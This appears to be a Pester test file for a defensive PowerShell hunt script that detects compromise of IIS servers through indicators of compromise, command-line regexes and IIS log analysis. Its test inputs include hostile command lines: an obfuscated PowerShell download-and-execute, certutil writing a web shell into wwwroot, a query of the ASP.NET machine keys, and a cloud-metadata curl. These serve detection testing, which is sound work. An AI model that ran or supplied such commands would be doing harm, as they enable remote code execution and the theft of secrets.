# Copyright (c) 2026 Valystrum and contributors. Licensed under the MIT License.
# Pester 5 tests for Valystrum NemesIIS Hunt. Cross-platform: they do not run the Windows checks.

BeforeAll {
    $script:ScriptPath = Join-Path $PSScriptRoot '..\src\Valystrum-NemesIIS-Hunt.ps1'
    $script:Source = Get-Content -LiteralPath $ScriptPath -Raw

    # Load only the IoC/regex block (between the IoC header and the helpers header).
    $start = $Source.IndexOf('$IocIPs = @(')
    $end = $Source.IndexOf('# ----------------------------------------------------------------- helpers')
    . ([scriptblock]::Create($Source.Substring($start, $end - $start)))
}

Describe 'Script file' {
    It 'parses without errors' {
        $tokens = $null; $errors = $null
        [System.Management.Automation.Language.Parser]::ParseFile($ScriptPath, [ref]$tokens, [ref]$errors) | Out-Null
        $errors | Should -BeNullOrEmpty
    }
    It 'carries the Valystrum copyright and MIT license notice' {
        $Source | Should -Match 'Copyright \(c\) 2026 Valystrum and contributors'
        $Source | Should -Match 'MIT'
    }
    It 'declares a version' {
        $Source | Should -Match 'Version:\s+\d+\.\d+\.\d+'
    }
}

Describe 'IoC data' {
    It 'has only valid IPv4 addresses' {
        foreach ($ip in $IocIPs) { [System.Net.IPAddress]::TryParse($ip, [ref]$null) | Should -BeTrue -Because $ip }
    }
    It 'has only SHA-256 hashes in lower case' {
        foreach ($h in $IocHashes.Keys) { $h | Should -MatchExactly '^[0-9a-f]{64}$' }
    }
    It 'compiles every regex' {
        foreach ($r in $CmdRegex, $SuspPath, $IpRegex, $DomainRegex) { { [regex]::new($r) } | Should -Not -Throw }
    }
}

Describe 'Command-line detection' {
    It 'flags <Line>' -ForEach @(
        @{ Line = 'cmd /c whoami&echo RCE:&set /a 12345678-1' }
        @{ Line = 'cmd /c echo NEMESIIS-RCE:abc-WEB01$&whoami' }
        @{ Line = 'reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s' }
        @{ Line = 'certutil -decode %TEMP%\s.b64 "C:\inetpub\wwwroot\w1a2b3c4d.aspx"' }
        @{ Line = 'C:\Windows\Temp\svchost.exe --bypass' }
        @{ Line = "powershell.exe iex(irm('http:{0}{0}x'-f[char]47))" }
        @{ Line = 'curl.exe http://169.254.169.254/latest/meta-data/' }
    ) {
        $Line | Should -Match $CmdRegex
    }
    It 'does not flag <Line>' -ForEach @(
        @{ Line = 'C:\Windows\System32\svchost.exe -k netsvcs -p' }
        @{ Line = 'C:\Windows\System32\inetsrv\w3wp.exe -ap "DefaultAppPool"' }
        @{ Line = 'ping 10.0.0.1' }
    ) {
        $Line | Should -Not -Match $CmdRegex
    }
    It 'matches IoC IPs only as whole addresses' {
        'GET / 38.107.226.234 200' | Should -Match $IpRegex
        'GET / 138.107.226.2345 200' | Should -Not -Match $IpRegex
    }
    It 'does not treat the real svchost as a suspicious path' {
        'C:\Windows\System32\svchost.exe -k netsvcs' | Should -Not -Match $SuspPath
    }
}

Describe 'Step 9 IIS log analysis' {
    BeforeAll {
        $script:LogDir = Join-Path ([IO.Path]::GetTempPath()) ("vnh-" + [guid]::NewGuid())
        New-Item -ItemType Directory -Path $LogDir | Out-Null
        @(
            '#Software: Microsoft Internet Information Services 10.0'
            '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status sc-bytes time-taken'
            '2026-12-09 10:00:01 10.0.0.5 GET /default.aspx - 443 - 38.107.226.234 curl 200 0 0 5120 12'
            '2026-12-09 10:00:05 10.0.0.5 GET /dump.zip - 443 - 45.86.68.64 curl 200 0 0 900000 50'
            '2026-12-09 10:01:00 10.0.0.5 GET /index.html - 443 - 192.0.2.10 Mozilla 200 0 0 300 2'
        ) | Set-Content -LiteralPath (Join-Path $LogDir 'u_ex261209.log')

        $script:Results = New-Object System.Collections.Generic.List[object]
        function Add-Finding($Check, $Severity, $Detail) { $script:Results.Add([pscustomobject]@{ Check = $Check; Severity = $Severity; Detail = $Detail }) }
        $staged = @([pscustomobject]@{ Name = 'dump.zip' })
        $logFiles = @(Get-ChildItem -LiteralPath $LogDir -File)

        $a = $Source.IndexOf('$exploitRx = ')
        $b = $Source.IndexOf('# Outbound connections from IIS')
        . ([scriptblock]::Create($Source.Substring($a, $b - $a)))
    }
    AfterAll { Remove-Item -LiteralPath $LogDir -Recurse -Force -ErrorAction SilentlyContinue }

    It 'reports the staged file download as High' {
        ($Results | Where-Object { $_.Check -eq 'Staged file downloaded' -and $_.Severity -eq 'High' }).Count | Should -Be 1
    }
    It 'reports bytes returned to each attacker IP' {
        $r = @($Results | Where-Object Check -eq 'Data returned to attacker (IIS)')
        $r.Count | Should -Be 2
        ($r.Detail -join ' ') | Should -Match '900,000 bytes'
    }
    It 'ignores normal traffic' {
        ($Results.Detail -join ' ') | Should -Not -Match '192\.0\.2\.10'
    }
}
